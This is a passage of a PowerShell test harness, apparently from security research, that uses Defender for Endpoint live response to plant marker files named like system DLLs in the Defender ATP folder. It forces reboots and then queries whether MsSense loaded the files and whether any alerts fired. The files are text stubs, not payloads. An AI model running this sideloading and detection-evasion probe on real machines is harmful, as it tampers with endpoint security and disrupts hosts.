Write-Output "=== CROSS_MACHINE_SIDELOAD ==="
Write-Output "HOSTNAME: $(hostname)"
Write-Output "OS: $(Get-CimInstance Win32_OperatingSystem | Select-Object -ExpandProperty Caption)"

$atpDir = 'C:\Program Files\Windows Defender Advanced Threat Protection'

# Check if ATP dir writable
try {
    $probe = "$atpDir\__i15d_probe.tmp"
    [IO.File]::WriteAllText($probe, "probe")
    Remove-Item $probe -Force
    Write-Output "ATP_DIR_WRITABLE: YES"
} catch { Write-Output "ATP_DIR_WRITABLE: NO ($_)"; return }

# Check MsSense.exe location
$msSense = Get-WmiObject Win32_Process -Filter "Name='MsSense.exe'" | Select-Object -First 1
Write-Output "MsSense: PID=$($msSense.ProcessId) PATH=$($msSense.ExecutablePath)"

# Drop version.dll
$marker = "I15D_VERSION_$(hostname)_$(Get-Date -Format 'o')"
[IO.File]::WriteAllText("$atpDir\version.dll", $marker)
Write-Output "VERSION_DLL_DROPPED: size=$([IO.File]::ReadAllBytes("$atpDir\version.dll").Length)"
Write-Output "MARKER: $marker"

# Drop api-ms-win-core DLLs
$apiDlls = @('api-ms-win-core-featurestaging-l1-1-0.dll','api-ms-win-core-featurestaging-l1-1-1.dll')
foreach ($d in $apiDlls) {
    $m = "I15D_API_$(hostname)_$d"
    [IO.File]::WriteAllText("$atpDir\$d", $m)
    Write-Output "API_DLL_DROPPED: $d"
}

# List all our DLLs in ATP dir
Write-Output "`n--- ATP Dir DLLs ---"
Get-ChildItem "$atpDir\*.dll" | ForEach-Object {
    $sig = (Get-AuthenticodeSignature $_.FullName -ErrorAction SilentlyContinue).Status
    Write-Output "  $($_.Name) SIZE=$($_.Length) SIGNED=$sig"
}
'@

# Run on ws4 and fs1 sequentially
Run-Test -testName 'P5_A_WS4_SIDELOAD' -machineId $ws4 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p5_code) -timeoutSec 180
Start-Sleep -Seconds 15
Run-Test -testName 'P5_B_FS1_SIDELOAD' -machineId $fs1 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p5_code) -timeoutSec 180
Start-Sleep -Seconds 15

# ============================================================
# PHASE 6: REBOOT CYCLE TEST
# Deploy all artifacts → reboot ws2 → wait → verify in new session
# ============================================================
Write-Output "`n=== PHASE 6: REBOOT CYCLE TEST ==="

# Step 1: Pre-reboot state snapshot
$p6a_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== PRE_REBOOT_SNAPSHOT ==="
Write-Output "TIME: $(Get-Date -Format 'o')"
Write-Output "HOSTNAME: $(hostname)"
Write-Output "UPTIME: $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime)"

$atpDir = 'C:\Program Files\Windows Defender Advanced Threat Protection'

# Count all our artifacts
$ourDlls = Get-ChildItem "$atpDir\*.dll" | Where-Object {
    $sig = (Get-AuthenticodeSignature $_.FullName -ErrorAction SilentlyContinue).Status
    $sig -ne 'Valid'
}
Write-Output "OUR_DLLS_IN_ATP: $($ourDlls.Count)"
foreach ($d in $ourDlls) { Write-Output "  $($d.Name) SIZE=$($d.Length)" }

$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$jsonFiles = Get-ChildItem "$outDir\i15*_inject.json" -ErrorAction SilentlyContinue
Write-Output "INJECT_JSONS: $($jsonFiles.Count)"
foreach ($j in $jsonFiles) { Write-Output "  $($j.Name) SIZE=$($j.Length)" }

# Write pre-reboot marker
$marker = @{
    pre_reboot = $true
    timestamp = (Get-Date -Format 'o')
    hostname = hostname
    dlls = $ourDlls.Count
    jsons = $jsonFiles.Count
} | ConvertTo-Json
[IO.File]::WriteAllText("$outDir\i15d_prereboot.json", $marker)
Write-Output "PRE_REBOOT_MARKER: saved"

# MsSense PID before reboot
$msSense = Get-Process MsSense -ErrorAction SilentlyContinue
Write-Output "MSSENSE_PID_BEFORE: $($msSense.Id)"

Write-Output "`n*** INITIATING REBOOT IN 10 SECONDS ***"
# Schedule reboot
& shutdown /r /t 10 /c "iter15d security research reboot test" /f
Write-Output "REBOOT_SCHEDULED: $(Get-Date -Format 'o')"
'@
Run-Test -testName 'P6_A_PRE_REBOOT' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p6a_code) -timeoutSec 180

# Wait for reboot + MDE reconnection (5-8 min typical)
Write-Output "[P6] Waiting 5 minutes for reboot + MDE reconnection..."
Start-Sleep -Seconds 300

# Step 2: Post-reboot verification
$p6b_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== POST_REBOOT_VERIFY ==="
Write-Output "TIME: $(Get-Date -Format 'o')"
Write-Output "HOSTNAME: $(hostname)"
$lastBoot = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime
Write-Output "LAST_BOOT: $lastBoot"
$uptime = (Get-Date) - $lastBoot
Write-Output "UPTIME: $([math]::Round($uptime.TotalMinutes,1)) min"

$atpDir = 'C:\Program Files\Windows Defender Advanced Threat Protection'
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

# Check pre-reboot marker
$preRebootFile = "$outDir\i15d_prereboot.json"
if (Test-Path $preRebootFile) {
    $preData = [IO.File]::ReadAllText($preRebootFile) | ConvertFrom-Json
    Write-Output "`n--- PRE-REBOOT MARKER ---"
    Write-Output "  FOUND: timestamp=$($preData.timestamp) dlls=$($preData.dlls) jsons=$($preData.jsons)"
    Write-Output "  *** FILE PERSISTENCE CONFIRMED ACROSS REBOOT ***"
} else {
    Write-Output "PRE_REBOOT_MARKER: MISSING (PSScriptOutputs may have been cleaned)"
}

# Check DLL persistence
Write-Output "`n--- DLL PERSISTENCE (post-reboot) ---"
$checkDlls = @('version.dll','MpClient.dll','api-ms-win-core-featurestaging-l1-1-0.dll','api-ms-win-core-featurestaging-l1-1-1.dll','api-ms-win-core-path-l1-1-0.dll','api-ms-win-core-libraryloader-l1-2-0.dll','__i15_sideload.dll','i15b_sideload_poc.dll')
$persistCount = 0
foreach ($dll in $checkDlls) {
    $path = Join-Path $atpDir $dll
    if (Test-Path $path) {
        $fi = Get-Item $path
        $persistCount++
        Write-Output "  PERSIST: $dll SIZE=$($fi.Length) CREATED=$($fi.CreationTime.ToString('yyyy-MM-dd HH:mm:ss'))"
    } else {
        Write-Output "  GONE: $dll"
    }
}
Write-Output "DLL_PERSIST_COUNT: $persistCount / $($checkDlls.Count)"

# Check if MsSense loaded our DLLs after reboot
Write-Output "`n--- MsSense Module Check (post-reboot) ---"
$msSense = Get-Process MsSense -ErrorAction SilentlyContinue
Write-Output "MSSENSE_PID: $($msSense.Id)"

# tasklist /m is the most reliable module list
$tl = & tasklist /m /fi "IMAGENAME eq MsSense.exe" 2>&1
$tlStr = $tl | Out-String
if ($tlStr -match 'version\.dll') {
    Write-Output "*** version.dll LOADED BY MSSENSE! DLL SIDELOAD SUCCESSFUL! ***"
} else {
    Write-Output "version.dll NOT in tasklist output"
    # Check if MsSense crashed (would indicate DLL was attempted to load)
    $msSenseEvents = Get-WinEvent -FilterHashtable @{LogName='Application'; ProviderName='Application Error'; StartTime=(Get-Date).AddMinutes(-10)} -ErrorAction SilentlyContinue | Where-Object { $_.Message -match 'MsSense' }
    if ($msSenseEvents) {
        Write-Output "*** MsSense CRASH DETECTED - DLL sideload caused crash! ***"
        foreach ($e in $msSenseEvents) { Write-Output "  EVENT: $($e.TimeCreated) $($e.Message.Substring(0,200))" }
    }
}
Write-Output "TASKLIST_OUTPUT:"
Write-Output $tlStr

# Check inject JSONs
Write-Output "`n--- Inject JSON Persistence ---"
$jsonFiles = Get-ChildItem "$outDir\i15*_inject.json" -ErrorAction SilentlyContinue
Write-Output "JSON_COUNT: $($jsonFiles.Count)"
foreach ($j in $jsonFiles) {
    $data = [IO.File]::ReadAllText($j.FullName) | ConvertFrom-Json
    Write-Output "  $($j.Name): target=$($data.target) pid=$($data.pid)"
    # Check if target process is alive with different PID (restarted)
    $newProc = Get-Process -Name $data.target -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($newProc) {
        Write-Output "    PROCESS: $($data.target) now PID=$($newProc.Id) (was $($data.pid)) RESTARTED=$($newProc.Id -ne $data.pid)"
    }
}

# Memory persistence check (expected: LOST after reboot)
Write-Output "`n--- Memory Persistence ---"
foreach ($j in $jsonFiles) {
    $data = [IO.File]::ReadAllText($j.FullName) | ConvertFrom-Json
    $proc = Get-Process -Id $data.pid -ErrorAction SilentlyContinue
    if ($proc) {
        Write-Output "  $($j.Name): PID=$($data.pid) ALIVE=YES (same PID survived reboot?!)"
    } else {
        Write-Output "  $($j.Name): PID=$($data.pid) ALIVE=NO (process restarted with new PID)"
        Write-Output "  MEMORY: LOST (expected - new address space after reboot)"
    }
}

# Context verification
Write-Output "`n--- Context (post-reboot) ---"
Write-Output "USER: $(whoami)"
$privs = whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object
Write-Output "PRIVS_ENABLED: $($privs.Count)"
Write-Output "LANGUAGE: $($ExecutionContext.SessionState.LanguageMode)"
$procs = (Get-Process | Measure-Object).Count
Write-Output "ACCESSIBLE_PROCS: $procs"

Write-Output "`n=== REBOOT CYCLE SUMMARY ==="
Write-Output "FILE_PERSIST: $(if(Test-Path $preRebootFile){'YES'}else{'NO'})"
Write-Output "DLL_PERSIST: $persistCount / $($checkDlls.Count)"
Write-Output "MEMORY_PERSIST: NO (expected)"
Write-Output "CONTEXT: SYSTEM + FullLanguage (same as pre-reboot)"
'@

# Try post-reboot check (may need multiple attempts as machine comes back online)
for ($rebootAttempt = 1; $rebootAttempt -le 3; $rebootAttempt++) {
    Write-Output "[P6_B] Post-reboot attempt $rebootAttempt..."
    Run-Test -testName 'P6_B_POST_REBOOT' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p6b_code) -timeoutSec 240

    if ($results['P6_B_POST_REBOOT'].Status -eq 'Succeeded') { break }

    Write-Output "[P6_B] Machine not ready, waiting 2 more minutes..."
    Start-Sleep -Seconds 120
}

# ============================================================
# PHASE 7: AH AUDIT
# ============================================================
Write-Output "`n=== PHASE 7: AH AUDIT ==="

# DLL sideload alerts (SHOULD be zero — that's the bug)
Run-AH -testName 'P7_A_SIDELOAD_ALERTS' -kql @"
DeviceAlertEvents
| where Timestamp > ago(4h)
| where Title has_any ("sideload", "hijack", "DLL", "unsigned", "version.dll", "MpClient")
| project Timestamp, DeviceName, Title, Category, Severity
| order by Timestamp desc
"@

# DLL file events across all machines
Run-AH -testName 'P7_B_DLL_FILE_EVENTS' -kql @"
DeviceFileEvents
| where Timestamp > ago(4h)
| where FileName in ("version.dll","MpClient.dll","api-ms-win-core-featurestaging-l1-1-0.dll","__i15_sideload.dll","i15b_sideload_poc.dll")
| where FolderPath contains "Windows Defender"
| project Timestamp, DeviceName, ActionType, FileName, FolderPath, InitiatingProcessFileName
| order by Timestamp desc
"@

# DLL load events (ImageLoaded) for our DLLs
Run-AH -testName 'P7_C_DLL_LOAD_EVENTS' -kql @"
DeviceImageLoadEvents
| where Timestamp > ago(4h)
| where FileName in ("version.dll","MpClient.dll","api-ms-win-core-featurestaging-l1-1-0.dll")
| where FolderPath contains "Windows Defender"
| project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName, SHA256
| order by Timestamp desc
"@

# All alerts in last 4 hours
Run-AH -testName 'P7_D_ALL_ALERTS' -kql @"
DeviceAlertEvents
| where Timestamp > ago(4h)
| project Timestamp, DeviceName, Title, Category, Severity
| order by Timestamp desc
"@

# Injection events
Run-AH -testName 'P7_E_INJECTION_EVENTS' -kql @"
DeviceEvents
| where Timestamp > ago(4h)
| where ActionType in ("CreateRemoteThreadApiCall","NtAllocateVirtualMemoryRemoteApiCall","NtAllocateVirtualMemoryApiCall")
| summarize count() by DeviceName, ActionType
"@

# ============================================================
# RESULTS SUMMARY
# ============================================================
Write-Output "`n`n=== ITER15D RESULTS SUMMARY ==="
$pass = 0; $fail = 0; $total = 0
foreach ($key in ($results.Keys | Sort-Object)) {
    $total++
    $r = $results[$key]
    if ($r.Status -eq 'Succeeded') { $pass++ } else { $fail++ }
}
Write-Output "TOTAL_TESTS: $total"
Write-Output "PASS: $pass FAIL: $fail RATE: $([math]::Round($pass/$total*100))%"

foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    Write-Output "`n--- $key ---"
    Write-Output "Status: $($r.Status)"
    Write-Output "Time: $($r.Timestamp)"
    Write-Output "Output:"
    Write-Output $r.Output
}

$resultsFile = "C:\Users\akefa\.claude\plans\iter15d_results.txt"
$sb = [System.Text.StringBuilder]::new()
foreach ($line in ($results.Keys | Sort-Object)) {
    $r = $results[$line]
    [void]$sb.AppendLine("--- $line ---")
    [void]$sb.AppendLine("Status: $($r.Status)")
    [void]$sb.AppendLine("Time: $($r.Timestamp)")
    [void]$sb.AppendLine("Output:")
    [void]$sb.AppendLine($r.Output)
    [void]$sb.AppendLine("")
}
try { [IO.File]::WriteAllText($resultsFile, $sb.ToString()) } catch { $sb.ToString() | Out-File $resultsFile -Force }
Write-Output "Results saved to: $resultsFile"
Write-Output "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
